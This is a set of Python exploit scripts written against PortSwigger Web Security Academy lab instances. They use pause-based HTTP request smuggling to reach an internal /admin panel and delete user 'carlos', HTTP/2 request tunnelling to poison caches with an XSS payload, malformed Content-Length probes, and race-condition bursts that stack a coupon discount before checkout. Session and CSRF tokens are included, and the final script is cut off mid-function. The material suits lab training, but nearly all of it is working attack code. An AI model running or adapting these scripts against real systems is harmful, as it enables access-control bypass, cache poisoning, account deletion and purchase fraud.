===== pause_admin.py =====
```
import socket, ssl, time

LAB_HOST = "0a20009a03ee22e283a27447007500e5.web-security-academy.net"

smuggled = (
    f"GET /admin/ HTTP/1.1\r\n"
    f"Host: localhost\r\n"
    f"\r\n"
)
smuggled_bytes = smuggled.encode()

headers = (
    f"POST /resources HTTP/1.1\r\n"
    f"Host: {LAB_HOST}\r\n"
    f"Connection: keep-alive\r\n"
    f"Content-Type: application/x-www-form-urlencoded\r\n"
    f"Content-Length: {len(smuggled_bytes)}\r\n"
    f"\r\n"
).encode()

flush_req = headers + smuggled_bytes

ctx = ssl.create_default_context()
sock = socket.create_connection((LAB_HOST, 443), timeout=90)
s = ctx.wrap_socket(sock, server_hostname=LAB_HOST)

print("sending first request headers...")
s.sendall(headers)

print("pausing 61s...")
time.sleep(61)

print("sending smuggled body (completes first request)...")
s.sendall(smuggled_bytes)

print("sending SECOND full request to flush queued response...")
s.sendall(flush_req)

s.settimeout(20)
data = b""
try:
    while True:
        chunk = s.recv(65535)
        if not chunk:
            print("[connection closed by server]")
            break
        data += chunk
        print(f"[got {len(chunk)} bytes, total {len(data)}]")
except socket.timeout:
    print("[timeout waiting for more data]")

s.close()
print("----- FULL RAW RESPONSE -----")
print(data.decode(errors="replace"))
```

===== pause_confirm2.py =====
```
import socket, ssl, time

LAB_HOST = "0a20009a03ee22e283a27447007500e5.web-security-academy.net"

smuggled = (
    f"GET /admin/ HTTP/1.1\r\n"
    f"Host: {LAB_HOST}\r\n"
    f"\r\n"
)
smuggled_bytes = smuggled.encode()

headers = (
    f"POST /resources HTTP/1.1\r\n"
    f"Host: {LAB_HOST}\r\n"
    f"Connection: keep-alive\r\n"
    f"Content-Type: application/x-www-form-urlencoded\r\n"
    f"Content-Length: {len(smuggled_bytes)}\r\n"
    f"\r\n"
).encode()

ctx = ssl.create_default_context()
sock = socket.create_connection((LAB_HOST, 443), timeout=70)
s = ctx.wrap_socket(sock, server_hostname=LAB_HOST)

print("sending headers...")
s.sendall(headers)

print("pausing 61s...")
time.sleep(61)

print("sending smuggled body...")
s.sendall(smuggled_bytes)

s.settimeout(20)
data = b""
try:
    while True:
        chunk = s.recv(65535)
        if not chunk:
            print("[connection closed by server]")
            break
        data += chunk
        print(f"[got {len(chunk)} bytes, total {len(data)}]")
except socket.timeout:
    print("[timeout waiting for more data]")

s.close()
print("----- FULL RAW RESPONSE -----")
print(data.decode(errors="replace"))
```

===== pause_confirm3.py =====
```
import socket, ssl, time

LAB_HOST = "0a20009a03ee22e283a27447007500e5.web-security-academy.net"

smuggled = (
    f"GET /admin/ HTTP/1.1\r\n"
    f"Host: {LAB_HOST}\r\n"
    f"\r\n"
)
smuggled_bytes = smuggled.encode()

headers = (
    f"POST /resources HTTP/1.1\r\n"
    f"Host: {LAB_HOST}\r\n"
    f"Connection: keep-alive\r\n"
    f"Content-Type: application/x-www-form-urlencoded\r\n"
    f"Content-Length: {len(smuggled_bytes)}\r\n"
    f"\r\n"
).encode()

flush_req = headers + smuggled_bytes

ctx = ssl.create_default_context()
sock = socket.create_connection((LAB_HOST, 443), timeout=90)
s = ctx.wrap_socket(sock, server_hostname=LAB_HOST)

print("sending first request headers...")
s.sendall(headers)

print("pausing 61s...")
time.sleep(61)

print("sending smuggled body (completes first request)...")
s.sendall(smuggled_bytes)

print("sending SECOND full request immediately (to flush queued response)...")
s.sendall(flush_req)

s.settimeout(20)
data = b""
try:
    while True:
        chunk = s.recv(65535)
        if not chunk:
            print("[connection closed by server]")
            break
        data += chunk
        print(f"[got {len(chunk)} bytes, total {len(data)}]")
except socket.timeout:
    print("[timeout waiting for more data]")

s.close()
print("----- FULL RAW RESPONSE -----")
print(data.decode(errors="replace"))
```

===== pause_confirm.py =====
```
import socket, ssl, time

LAB_HOST = "0a20009a03ee22e283a27447007500e5.web-security-academy.net"

smuggled = (
    f"GET /admin/ HTTP/1.1\r\n"
    f"Host: {LAB_HOST}\r\n"
    f"\r\n"
)
smuggled_bytes = smuggled.encode()

headers = (
    f"POST /resources HTTP/1.1\r\n"
    f"Host: {LAB_HOST}\r\n"
    f"Connection: keep-alive\r\n"
    f"Content-Type: application/x-www-form-urlencoded\r\n"
    f"Content-Length: {len(smuggled_bytes)}\r\n"
    f"\r\n"
).encode()

ctx = ssl.create_default_context()
sock = socket.create_connection((LAB_HOST, 443), timeout=70)
s = ctx.wrap_socket(sock, server_hostname=LAB_HOST)

print("sending headers...")
s.sendall(headers)

print("pausing 61s...")
time.sleep(61)

print("sending smuggled body...")
s.sendall(smuggled_bytes)

s.settimeout(10)
data = b""
try:
    while True:
        chunk = s.recv(65535)
        if not chunk:
            break
        data += chunk
except socket.timeout:
    pass

s.close()
print(data.decode(errors="replace"))
```

===== pause_delete.py =====
```
import socket, ssl, time

LAB_HOST = "0a20009a03ee22e283a27447007500e5.web-security-academy.net"
CSRF = "27tmATPUVX9RDmzxk0DvuSnInzejGdWW"

delete_body = f"csrf={CSRF}&username=carlos"
delete_body_bytes = delete_body.encode()

smuggled = (
    f"POST /admin/delete HTTP/1.1\r\n"
    f"Host: localhost\r\n"
    f"Content-Type: application/x-www-form-urlencoded\r\n"
    f"Content-Length: {len(delete_body_bytes)}\r\n"
    f"\r\n"
    f"{delete_body}"
)
smuggled_bytes = smuggled.encode()

headers = (
    f"POST /resources HTTP/1.1\r\n"
    f"Host: {LAB_HOST}\r\n"
    f"Connection: keep-alive\r\n"
    f"Content-Type: application/x-www-form-urlencoded\r\n"
    f"Content-Length: {len(smuggled_bytes)}\r\n"
    f"\r\n"
).encode()

flush_req = headers + smuggled_bytes

ctx = ssl.create_default_context()
sock = socket.create_connection((LAB_HOST, 443), timeout=90)
s = ctx.wrap_socket(sock, server_hostname=LAB_HOST)

print("sending first request headers...")
s.sendall(headers)

print("pausing 61s...")
time.sleep(61)

print("sending smuggled delete request (completes first request)...")
s.sendall(smuggled_bytes)

print("sending SECOND full request to flush queued response...")
s.sendall(flush_req)

s.settimeout(20)
data = b""
try:
    while True:
        chunk = s.recv(65535)
        if not chunk:
            print("[connection closed by server]")
            break
        data += chunk
        print(f"[got {len(chunk)} bytes, total {len(data)}]")
except socket.timeout:
    print("[timeout waiting for more data]")

s.close()
print("----- FULL RAW RESPONSE -----")
print(data.decode(errors="replace"))
```

===== pause_final.py =====
```
import socket, ssl, time, re

LAB_HOST = "0a20009a03ee22e283a27447007500e5.web-security-academy.net"
SESSION = "2xJzm9MnaNhID1C1D2ci4XUDLFO4Q6mC"

def smuggle(inner_req):
    inner_bytes = inner_req.encode()
    headers = (
        f"POST /resources HTTP/1.1\r\n"
        f"Host: {LAB_HOST}\r\n"
        f"Cookie: session={SESSION}\r\n"
        f"Connection: keep-alive\r\n"
        f"Content-Type: application/x-www-form-urlencoded\r\n"
        f"Content-Length: {len(inner_bytes)}\r\n"
        f"\r\n"
    ).encode()
    flush_req = headers + inner_bytes

    ctx = ssl.create_default_context()
    sock = socket.create_connection((LAB_HOST, 443), timeout=90)
    s = ctx.wrap_socket(sock, server_hostname=LAB_HOST)

    s.sendall(headers)
    time.sleep(61)
    s.sendall(inner_bytes)
    s.sendall(flush_req)

    s.settimeout(20)
    data = b""
    try:
        while True:
            chunk = s.recv(65535)
            if not chunk:
                break
            data += chunk
    except socket.timeout:
        pass
    s.close()
    return data.decode(errors="replace")

# STEP 1: fresh admin page, with trailing slash, with our session now included
admin_req = f"GET /admin/ HTTP/1.1\r\nHost: localhost\r\n\r\n"
print("===== STEP 1: fetching fresh admin page =====")
resp1 = smuggle(admin_req)
print(resp1)

match = re.search(r'name="csrf" value="([^"]+)"', resp1)
if not match:
    print("!!! No csrf token found. Stop and paste this output back.")
else:
    csrf = match.group(1)
    print(f"\n===== Got fresh csrf token: {csrf} =====\n")

    delete_body = f"csrf={csrf}&username=carlos"
    # NOTE: trailing slash on /admin/delete/ this time
    delete_req = (
        f"POST /admin/delete/ HTTP/1.1\r\n"
        f"Host: localhost\r\n"
        f"Content-Type: application/x-www-form-urlencoded\r\n"
        f"Content-Length: {len(delete_body)}\r\n"
        f"\r\n"
        f"{delete_body}"
    )
    print("===== STEP 2: sending delete with trailing slash + fresh token =====")
    resp2 = smuggle(delete_req)
    print(resp2)
```

===== pause_fresh2.py =====
```
import socket, ssl, time, re

LAB_HOST = "0a20009a03ee22e283a27447007500e5.web-security-academy.net"

def smuggle(path_and_headers_body):
    smuggled_bytes = path_and_headers_body.encode()

    headers = (
        f"POST /resources HTTP/1.1\r\n"
        f"Host: {LAB_HOST}\r\n"
        f"Connection: keep-alive\r\n"
        f"Content-Type: application/x-www-form-urlencoded\r\n"
        f"Content-Length: {len(smuggled_bytes)}\r\n"
        f"\r\n"
    ).encode()

    flush_req = headers + smuggled_bytes

    ctx = ssl.create_default_context()
    sock = socket.create_connection((LAB_HOST, 443), timeout=90)
    s = ctx.wrap_socket(sock, server_hostname=LAB_HOST)

    print("sending first request headers...")
    s.sendall(headers)
    print("pausing 61s...")
    time.sleep(61)
    print("sending smuggled request (completes first request)...")
    s.sendall(smuggled_bytes)
    print("sending SECOND full request to flush queued response...")
    s.sendall(flush_req)

    s.settimeout(20)
    data = b""
    try:
        while True:
            chunk = s.recv(65535)
            if not chunk:
                break
            data += chunk
    except socket.timeout:
        pass
    s.close()
    return data.decode(errors="replace")

# STEP 1: smuggle a GET /admin/ (WITH trailing slash) to pull a FRESH csrf token
admin_req = (
    f"GET /admin/ HTTP/1.1\r\n"
    f"Host: localhost\r\n"
    f"\r\n"
)
print("===== STEP 1: fetching fresh admin page =====")
resp1 = smuggle(admin_req)
print(resp1)

match = re.search(r'name="csrf" value="([^"]+)"', resp1)
if not match:
    print("!!! Could not find a fresh csrf token in the response above. Stop here and paste this output back.")
else:
    csrf = match.group(1)
    print(f"\n===== Got fresh csrf token: {csrf} =====\n")

    delete_body = f"csrf={csrf}&username=carlos"
    delete_req = (
        f"POST /admin/delete HTTP/1.1\r\n"
        f"Host: localhost\r\n"
        f"Content-Type: application/x-www-form-urlencoded\r\n"
        f"Content-Length: {len(delete_body)}\r\n"
        f"\r\n"
        f"{delete_body}"
    )
    print("===== STEP 2: sending delete with fresh token =====")
    resp2 = smuggle(delete_req)
    print(resp2)
```

===== pause_fresh.py =====
```
import socket, ssl, time, re

LAB_HOST = "0a20009a03ee22e283a27447007500e5.web-security-academy.net"

def smuggle(path_and_headers_body):
    """Sends: outer POST /resources (pause 61s) + smuggled request + flush copy.
    Returns the raw decoded response text."""
    smuggled_bytes = path_and_headers_body.encode()

    headers = (
        f"POST /resources HTTP/1.1\r\n"
        f"Host: {LAB_HOST}\r\n"
        f"Connection: keep-alive\r\n"
        f"Content-Type: application/x-www-form-urlencoded\r\n"
        f"Content-Length: {len(smuggled_bytes)}\r\n"
        f"\r\n"
    ).encode()

    flush_req = headers + smuggled_bytes

    ctx = ssl.create_default_context()
    sock = socket.create_connection((LAB_HOST, 443), timeout=90)
    s = ctx.wrap_socket(sock, server_hostname=LAB_HOST)

    print("sending first request headers...")
    s.sendall(headers)
    print("pausing 61s...")
    time.sleep(61)
    print("sending smuggled request (completes first request)...")
    s.sendall(smuggled_bytes)
    print("sending SECOND full request to flush queued response...")
    s.sendall(flush_req)

    s.settimeout(20)
    data = b""
    try:
        while True:
            chunk = s.recv(65535)
            if not chunk:
                break
            data += chunk
    except socket.timeout:
        pass
    s.close()
    return data.decode(errors="replace")

# STEP 1: smuggle a GET /admin to pull a FRESH csrf token
admin_req = (
    f"GET /admin HTTP/1.1\r\n"
    f"Host: localhost\r\n"
    f"\r\n"
)
print("===== STEP 1: fetching fresh admin page =====")
resp1 = smuggle(admin_req)
print(resp1)

match = re.search(r'name="csrf" value="([^"]+)"', resp1)
if not match:
    print("!!! Could not find a fresh csrf token in the response above. Stop here and paste this output back.")
else:
    csrf = match.group(1)
    print(f"\n===== Got fresh csrf token: {csrf} =====\n")

    # STEP 2: immediately smuggle the delete using that fresh token
    delete_body = f"csrf={csrf}&username=carlos"
    delete_req = (
        f"POST /admin/delete HTTP/1.1\r\n"
        f"Host: localhost\r\n"
        f"Content-Type: application/x-www-form-urlencoded\r\n"
        f"Content-Length: {len(delete_body)}\r\n"
        f"\r\n"
        f"{delete_body}"
    )
    print("===== STEP 2: sending delete with fresh token =====")
    resp2 = smuggle(delete_req)
    print(resp2)
```

===== ping.py =====
```
import socket, ssl
LAB_HOST = "0a65004804aee6fd82987e54007f0003.web-security-academy.net"
ctx = ssl.create_default_context()
sock = socket.create_connection((LAB_HOST, 443), timeout=10)
s = ctx.wrap_socket(sock, server_hostname=LAB_HOST)
s.sendall(f"GET / HTTP/1.1\r\nHost: {LAB_HOST}\r\nConnection: close\r\n\r\n".encode())
s.settimeout(6)
data = b""
try:
    while True:
        chunk = s.recv(65535)
        if not chunk: break
        data += chunk
except socket.timeout:
    pass
print(data[:200])
```

===== poison_loop.py =====
```
import h2.connection, h2.config, h2.events, socket, ssl, time

LAB_HOST = "0aad00b404a13c9b80687613005c008d.web-security-academy.net"

def poison():
    ctx = ssl.create_default_context()
    ctx.set_alpn_protocols(["h2"])
    sock = socket.create_connection((LAB_HOST, 443), timeout=10)
    s = ctx.wrap_socket(sock, server_hostname=LAB_HOST)

    config = h2.config.H2Configuration(client_side=True, validate_outbound_headers=False, normalize_outbound_headers=False)
    conn = h2.connection.H2Connection(config=config)
    conn.initiate_connection()
    s.sendall(conn.data_to_send())

    padding = "A" * 9000
    path_value = (
        f"/ HTTP/1.1\r\n"
        f"Host: {LAB_HOST}\r\n"
        f"\r\n"
        f"GET /resources?<script>alert(1)</script>{padding} HTTP/1.1\r\n"
        f"Foo: bar"
    )

    headers = [
        (":method", "HEAD"),
        (":authority", LAB_HOST),
        (":scheme", "https"),
        (":path", path_value),
    ]
    sid = conn.get_next_available_stream_id()
    conn.send_headers(sid, headers, end_stream=True)
    s.sendall(conn.data_to_send())

    s.settimeout(5)
    try:
        while True:
            chunk = s.recv(65535)
            if not chunk:
                break
            try:
                conn.receive_data(chunk)
            except Exception:
                pass
    except socket.timeout:
        pass
    s.close()

for i in range(20):
    poison()
    print(f"[{i+1}/20] poisoned, waiting...")
    time.sleep(5)
```

===== probe_0cl.py =====
```
import socket, ssl, time

LAB_HOST = "0ab1007e0413bbe3815d2fb300130085.web-security-academy.net"

def send_raw(raw_bytes, label):
    ctx = ssl.create_default_context()
    sock = socket.create_connection((LAB_HOST, 443), timeout=10)
    s = ctx.wrap_socket(sock, server_hostname=LAB_HOST)
    s.sendall(raw_bytes)
    s.settimeout(6)
    data = b""
    try:
        while True:
            chunk = s.recv(65535)
            if not chunk:
                break
            data += chunk
    except socket.timeout:
        pass
    s.close()
    status_line = data.split(b"\r\n", 1)[0] if data else b"(no response/timeout)"
    print(f"[{label}] {status_line} total_len={len(data)}")
    return data

smuggled_prefix = b"GET /404xyz HTTP/1.1\r\nHost: " + LAB_HOST.encode() + b"\r\nX-Ignore: x\r\n\r\n"

variants = {
    "A_duplicate_CL": (
        b"POST / HTTP/1.1\r\n"
        b"Host: " + LAB_HOST.encode() + b"\r\n"
        b"Content-Length: 0\r\n"
        b"Content-Length: " + str(len(smuggled_prefix)).encode() + b"\r\n"
        b"Connection: keep-alive\r\n"
        b"\r\n" + smuggled_prefix
    ),
    "B_tab_before_colon": (
        b"POST / HTTP/1.1\r\n"
        b"Host: " + LAB_HOST.encode() + b"\r\n"
        b"Content-Length\t: " + str(len(smuggled_prefix)).encode() + b"\r\n"
        b"Connection: keep-alive\r\n"
        b"\r\n" + smuggled_prefix
    ),
    "C_leading_zero": (
        b"POST / HTTP/1.1\r\n"
        b"Host: " + LAB_HOST.encode() + b"\r\n"
        b"Content-Length: 0" + str(len(smuggled_prefix)).encode() + b"\r\n"
        b"Connection: keep-alive\r\n"
        b"\r\n" + smuggled_prefix
    ),
    "D_plus_sign": (
        b"POST / HTTP/1.1\r\n"
        b"Host: " + LAB_HOST.encode() + b"\r\n"
        b"Content-Length: +" + str(len(smuggled_prefix)).encode() + b"\r\n"
        b"Connection: keep-alive\r\n"
        b"\r\n" + smuggled_prefix
    ),
    "E_trailing_space_value": (
        b"POST / HTTP/1.1\r\n"
        b"Host: " + LAB_HOST.encode() + b"\r\n"
        b"Content-Length: " + str(len(smuggled_prefix)).encode() + b" \r\n"
        b"Connection: keep-alive\r\n"
        b"\r\n" + smuggled_prefix
    ),
}

for label, req in variants.items():
    send_raw(req, label)
    time.sleep(1)

print("\n--- Testing B_tab_before_colon sent twice, same connection ---")
ctx = ssl.create_default_context()
sock = socket.create_connection((LAB_HOST, 443), timeout=10)
s = ctx.wrap_socket(sock, server_hostname=LAB_HOST)
req_b = variants["B_tab_before_colon"]
s.sendall(req_b)
s.settimeout(5)
data1 = b""
try:
    while True:
        chunk = s.recv(65535)
        if not chunk:
            break
        data1 += chunk
except socket.timeout:
    pass
print(f"[B first send] {data1[:100]}")

s.sendall(req_b)
data2 = b""
try:
    while True:
        chunk = s.recv(65535)
        if not chunk:
            break
        data2 += chunk
except socket.timeout:
    pass
print(f"[B second send] {data2[:300]}")
s.close()
```

===== race_and_checkout2.py =====
```
#!/usr/bin/env python3
import socket, ssl, time, re, sys
import requests
from urllib.parse import urlparse
import h2.connection

LAB = "https://0a72000803b605ef80aba3ee002b0069.web-security-academy.net"
HOST = urlparse(LAB).netloc
USER = "wiener"
PASS = "peter"
JACKET_ID = 1
N = 25
TIMEOUT = 10

def get_csrf(html):
    m = re.search(r'name="csrf" value="([^"]+)"', html)
    return m.group(1) if m else None

def get_total(html):
    m = re.search(r'Total:</th>\s*<th>\$?([\d.,]+)</th>', html)
    return m.group(1) if m else None

def log(msg):
    print(f"[+] {msg}", flush=True)

def main():
    s = requests.Session()
    s.headers.update({"User-Agent": "Mozilla/5.0"})

    r = s.get(f"{LAB}/login", timeout=TIMEOUT)
    csrf = get_csrf(r.text)
    r = s.post(f"{LAB}/login", data={"csrf": csrf, "username": USER, "password": PASS}, timeout=TIMEOUT)
    if "/my-account" not in r.url:
        print("FATAL: login failed"); sys.exit(1)
    log("Logged in.")

    r = s.get(f"{LAB}/product?productId={JACKET_ID}", timeout=TIMEOUT)
    csrf = get_csrf(r.text)
    s.post(f"{LAB}/cart", data={"csrf": csrf, "productId": str(JACKET_ID), "redir": "PRODUCT", "quantity": "1"}, timeout=TIMEOUT)
    log("Jacket added.")

    r = s.get(f"{LAB}/cart", timeout=TIMEOUT)
    csrf = get_csrf(r.text)
    cookie = "; ".join(f"{k}={v}" for k, v in s.cookies.get_dict().items())
    log(f"Cart csrf={csrf}, total now ${get_total(r.text)}")

    ctx = ssl.create_default_context()
    ctx.check_hostname = False
    ctx.verify_mode = ssl.CERT_NONE
    ctx.set_alpn_protocols(["h2"])
    raw = socket.create_connection((HOST, 443), timeout=10)
    sock = ctx.wrap_socket(raw, server_hostname=HOST)
    if sock.selected_alpn_protocol() != "h2":
        print("FATAL: no HTTP/2"); sys.exit(1)
    log("HTTP/2 negotiated.")

    conn = h2.connection.H2Connection()
    conn.initiate_connection()
    sock.sendall(conn.data_to_send())
    sock.settimeout(2)
    try:
        data = sock.recv(65535)
        conn.receive_data(data)
        sock.sendall(conn.data_to_send())
    except socket.timeout:
        pass

    body = f"csrf={csrf}&coupon=PROMO20".encode()
    headers = [
        (":method", "POST"), (":path", "/cart/coupon"), (":scheme", "https"), (":authority", HOST),
        ("cookie", cookie), ("content-type", "application/x-www-form-urlencoded"),
        ("content-length", str(len(body))),
    ]
    log(f"Building {N} multiplexed requests...")
    for _ in range(N):
        sid = conn.get_next_available_stream_id()
        conn.send_headers(sid, headers, end_stream=False)
        conn.send_data(sid, body, end_stream=True)

    payload = conn.data_to_send()
    log(f"Firing {N} requests in one write ({len(payload)} bytes)...")
    sock.sendall(payload)

    # CRITICAL: read responses before closing — don't RST the connection
    # while the server is still processing buffered frames
    sock.settimeout(4)
    try:
        while True:
            data = sock.recv(65535)
            if not data:
                break
            conn.receive_data(data)
            to_send = conn.data_to_send()
            if to_send:
                sock.sendall(to_send)
    except (socket.timeout, OSError):
        pass
    sock.close()
    log("Responses drained, connection closed cleanly.")

    time.sleep(1.5)
    total = None
    for attempt in range(5):
        try:
            r = s.get(f"{LAB}/cart", timeout=TIMEOUT)
            total = get_total(r.text)
            if total:
                break
        except Exception as e:
            log(f"cart check attempt {attempt+1} failed ({e}), retrying...")
            time.sleep(2 * (attempt + 1))

    if total is None:
        print("[-] Could not read cart total."); sys.exit(1)

    log(f"Cart total after burst: ${total}")
    val = float(total.replace(",", ""))
    if val > 50.00:
        print("[-] Still above $50 store credit. Not checking out.")
        sys.exit(1)

    csrf = get_csrf(r.text)
    log("Under store credit — checking out NOW in the same session...")
    r = s.post(f"{LAB}/cart/checkout", data={"csrf": csrf}, timeout=TIMEOUT)
    print("Checkout status:", r.status_code)
    print(r.text[:1500])

    r = s.get(f"{LAB}/cart", timeout=TIMEOUT)
    print("\nLab solved now?", "is-solved" in r.text)

if __name__ == "__main__":
    main()
```

===== race_and_checkout.py =====
```
#!/usr/bin/env python3
import socket, ssl, time, re, sys
import requests
from urllib.parse import urlparse
import h2.connection

LAB = "https://0a72000803b605ef80aba3ee002b0069.web-security-academy.net"
HOST = urlparse(LAB).netloc
USER = "wiener"
PASS = "peter"
JACKET_ID = 1
N = 25
TIMEOUT = 10

def get_csrf(html):
    m = re.search(r'name="csrf" value="([^"]+)"', html)
    return m.group(1) if m else None

def get_total(html):
    m = re.search(r'Total:</th>\s*<th>\$?([\d.,]+)</th>', html)
    return m.group(1) if m else None

def log(msg):
    print(f"[+] {msg}", flush=True)

def main():
    s = requests.Session()
    s.headers.update({"User-Agent": "Mozilla/5.0"})

    r = s.get(f"{LAB}/login", timeout=TIMEOUT)
    csrf = get_csrf(r.text)
    r = s.post(f"{LAB}/login", data={"csrf": csrf, "username": USER, "password": PASS}, timeout=TIMEOUT)
    if "/my-account" not in r.url:
        print("FATAL: login failed"); sys.exit(1)
    log("Logged in (this session will be used all the way through checkout).")

    r = s.get(f"{LAB}/product?productId={JACKET_ID}", timeout=TIMEOUT)
    csrf = get_csrf(r.text)
    s.post(f"{LAB}/cart", data={"csrf": csrf, "productId": str(JACKET_ID), "redir": "PRODUCT", "quantity": "1"}, timeout=TIMEOUT)
    log("Jacket added.")

    r = s.get(f"{LAB}/cart", timeout=TIMEOUT)
    csrf = get_csrf(r.text)
    cookie = "; ".join(f"{k}={v}" for k, v in s.cookies.get_dict().items())
    log(f"Cart csrf={csrf}, total now ${get_total(r.text)}")

    ctx = ssl.create_default_context()
    ctx.check_hostname = False
    ctx.verify_mode = ssl.CERT_NONE
    ctx.set_alpn_protocols(["h2"])
    raw = socket.create_connection((HOST, 443), timeout=10)
    sock = ctx.wrap_socket(raw, server_hostname=HOST)
    if sock.selected_alpn_protocol() != "h2":
        print("FATAL: no HTTP/2"); sys.exit(1)
    log("HTTP/2 negotiated.")

    conn = h2.connection.H2Connection()
    conn.initiate_connection()
    sock.sendall(conn.data_to_send())
    sock.settimeout(2)
    try:
        data = sock.recv(65535)
        conn.receive_data(data)
        sock.sendall(conn.data_to_send())
    except socket.timeout:
        pass

    body = f"csrf={csrf}&coupon=PROMO20".encode()
    headers = [
        (":method", "POST"), (":path", "/cart/coupon"), (":scheme", "https"), (":authority", HOST),
        ("cookie", cookie), ("content-type", "application/x-www-form-urlencoded"),
        ("content-length", str(len(body))),
    ]
    log(f"Building {N} multiplexed requests...")
    for _ in range(N):
        sid = conn.get_next_available_stream_id()
        conn.send_headers(sid, headers, end_stream=False)
        conn.send_data(sid, body, end_stream=True)

    payload = conn.data_to_send()
    log(f"Firing {N} requests in one write ({len(payload)} bytes)...")
    sock.sendall(payload)
    sock.close()

    # SAME session s, no new login, check total
    time.sleep(1.5)
    total = None
    for attempt in range(5):
        try:
            r = s.get(f"{LAB}/cart", timeout=TIMEOUT)
            total = get_total(r.text)
            if total:
                break
        except Exception as e:
            log(f"cart check attempt {attempt+1} failed ({e}), retrying...")
            time.sleep(2 * (attempt + 1))

    if total is None:
        print("[-] Could not read cart total."); sys.exit(1)

    log(f"Cart total after burst: ${total}")
    val = float(total.replace(",", ""))
    if val > 50.00:
        print("[-] Still above $50 store credit. Not checking out.")
        sys.exit(1)

    # SAME session s, checkout immediately, no delay, no new login
    csrf = get_csrf(r.text)
    log("Under store credit — checking out NOW in the same session...")
    r = s.post(f"{LAB}/cart/checkout", data={"csrf": csrf}, timeout=TIMEOUT)
    print("Checkout status:", r.status_code)
    print(r.text[:1500])

    r = s.get(f"{LAB}/cart", timeout=TIMEOUT)
    print("\nLab solved now?", "is-solved" in r.text)

if __name__ == "__main__":
    main()
```

===== race_compound.py =====
```
import socket
import ssl
import threading
import re
import math
import time
import requests
from urllib.parse import urlparse

LAB = "https://0a260074045b554d80b1e9d800d700d0.web-security-academy.net"
CREDS = {"username": "wiener", "password": "peter"}
JACKET_PRODUCT_ID = "1"
CREDIT = 50.00
BURST_SIZE = 40
MAX_COMPOUND_ROUNDS = 8
HTTP_TIMEOUT = 10
READY_WAIT_MAX = 6

parsed = urlparse(LAB)
HOST = parsed.hostname
PORT = 443

CSRF_RE = re.compile(r'name="csrf" value="([^"]+)"')
PRICE_RE = re.compile(r'\$([0-9]+\.[0-9]{2})')


def get_csrf(session, path):
    r = session.get(f"{LAB}{path}", timeout=HTTP_TIMEOUT)
    m = CSRF_RE.search(r.text)
    return (m.group(1) if m else None), r.text


def login(session):
    csrf, _ = get_csrf(session, "/login")
    session.post(f"{LAB}/login", data={
        "csrf": csrf, "username": CREDS["username"], "password": CREDS["password"]
    }, timeout=HTTP_TIMEOUT)


def add_to_cart(session):
    csrf, _ = get_csrf(session, f"/product?productId={JACKET_PRODUCT_ID}")
    session.post(f"{LAB}/cart", data={
        "csrf": csrf, "productId": JACKET_PRODUCT_ID, "redir": "PRODUCT", "quantity": "1"
    }, timeout=HTTP_TIMEOUT)


def get_cart_total(session):
    r = session.get(f"{LAB}/cart", timeout=HTTP_TIMEOUT)
    prices = PRICE_RE.findall(r.text)
    return r.text, (float(prices[-1]) if prices else None)


def remove_coupon(session):
    csrf, _ = get_csrf(session, "/cart")
    session.post(f"{LAB}/cart/coupon/remove", data={
        "csrf": csrf, "coupon": "PROMO20"
    }, timeout=HTTP_TIMEOUT)


def checkout(session):
    csrf, _ = get_csrf(session, "/cart")
    r = session.post(f"{LAB}/cart/checkout", data={"csrf": csrf}, timeout=HTTP_TIMEOUT)
    return r.status_code, r.text


def cookie_header(session):
    jar = session.cookies.get_dict()
    return "; ".join(f"{k}={v}" for k, v in jar.items())


def build_request_bytes(csrf, cookies):
    body = f"csrf={csrf}&coupon=PROMO20"
    req = (
        f"POST /cart/coupon HTTP/1.1\r\n"
        f"Host: {HOST}\r\n"
        f"Cookie: {cookies}\r\n"
        f"Content-Type: application/x-www-form-urlencoded\r\n"
        f"Content-Length: {len(body)}\r\n"
        f"Connection: close\r\n"
        f"\r\n"
        f"{body}"
    ).encode()
    return req[:-1], req[-1:]


ready_lock = threading.Lock()
ready_count = [0]


def worker(idx, head, tail, release_event, results):
    sock = None
    try:
        ctx = ssl.create_default_context()
        raw = socket.create_connection((HOST, PORT), timeout=8)
        raw.setsockopt(socket.IPPROTO_TCP, socket.TCP_NODELAY, 1)
        sock = ctx.wrap_socket(raw, server_hostname=HOST)
        sock.sendall(head)

        with ready_lock:
            ready_count[0] += 1

        released = release_event.wait(timeout=READY_WAIT_MAX + 5)
        if not released:
            results[idx] = b"NEVER_RELEASED"
            return

        sock.sendall(tail)
        sock.settimeout(8)
        resp = b""
        try:
            while True:
                chunk = sock.recv(4096)
                if not chunk:
                    break
                resp += chunk
                if len(resp) > 2000:
                    break
        except socket.timeout:
            pass
        results[idx] = resp
    except Exception as e:
        results[idx] = ("CONNECT_FAIL:" + str(e)).encode()
    finally:
        if sock:
            try:
                sock.close()
            except Exception:
                pass


def single_packet_burst(csrf, cookies, n):
    release_event = threading.Event()
    results = [None] * n
    ready_count[0] = 0
    threads = []
    for i in range(n):
        head, tail = build_request_bytes(csrf, cookies)
        t = threading.Thread(target=worker, args=(i, head, tail, release_event, results))
        t.start()
        threads.append(t)

    deadline = time.time() + READY_WAIT_MAX
    while time.time() < deadline:
        with ready_lock:
            if ready_count[0] >= n:
                break
        time.sleep(0.05)

    with ready_lock:
        ready_now = ready_count[0]
    release_event.set()

    for t in threads:
        t.join(timeout=15)

    failed = sum(1 for r in results if r is not None and (r.startswith(b"CONNECT_FAIL") or r == b"NEVER_RELEASED"))
    print(f"[*]     burst: {ready_now}/{n} ready, {failed} failed")


def main():
    session = requests.Session()
    print("[*] Logging in and adding jacket to cart...")
    login(session)
    add_to_cart(session)

    _, total = get_cart_total(session)
    print(f"[*] Starting total: ${total}")

    for round_num in range(1, MAX_COMPOUND_ROUNDS + 1):
        if total <= CREDIT:
            print(f"[+] Total ${total:.2f} is within credit ${CREDIT:.2f}! Checking out...")
            status, body = checkout(session)
            print(f"[*] Checkout status: {status}")
            if "congratulations" in body.lower() or "solved" in body.lower():
                print("[+] LAB SOLVED")
            else:
                print("[*] Checkout response snippet:", body[:400])
            return

        print(f"[*] Compound round {round_num}: racing coupon apply on top of ${total:.2f}...")
        csrf, _ = get_csrf(session, "/cart")
        cookies = cookie_header(session)
        single_packet_burst(csrf, cookies, BURST_SIZE)

        _, new_total = get_cart_total(session)

        if new_total is None or new_total >= total:
            print(f"[!] Round {round_num}: no reduction landed (still ${new_total}), retrying same round without removing...")
            continue

        ratio = new_total / total
        stacks = round(math.log(ratio, 0.8)) if ratio < 1 else 0
        print(f"[*] Compound round {round_num}: ${total:.2f} -> ${new_total:.2f}  (~{stacks} stack(s))")
        total = new_total

        if total > CREDIT:
            print(f"[*] Still above credit, removing coupon to reset the 'already applied' flag...")
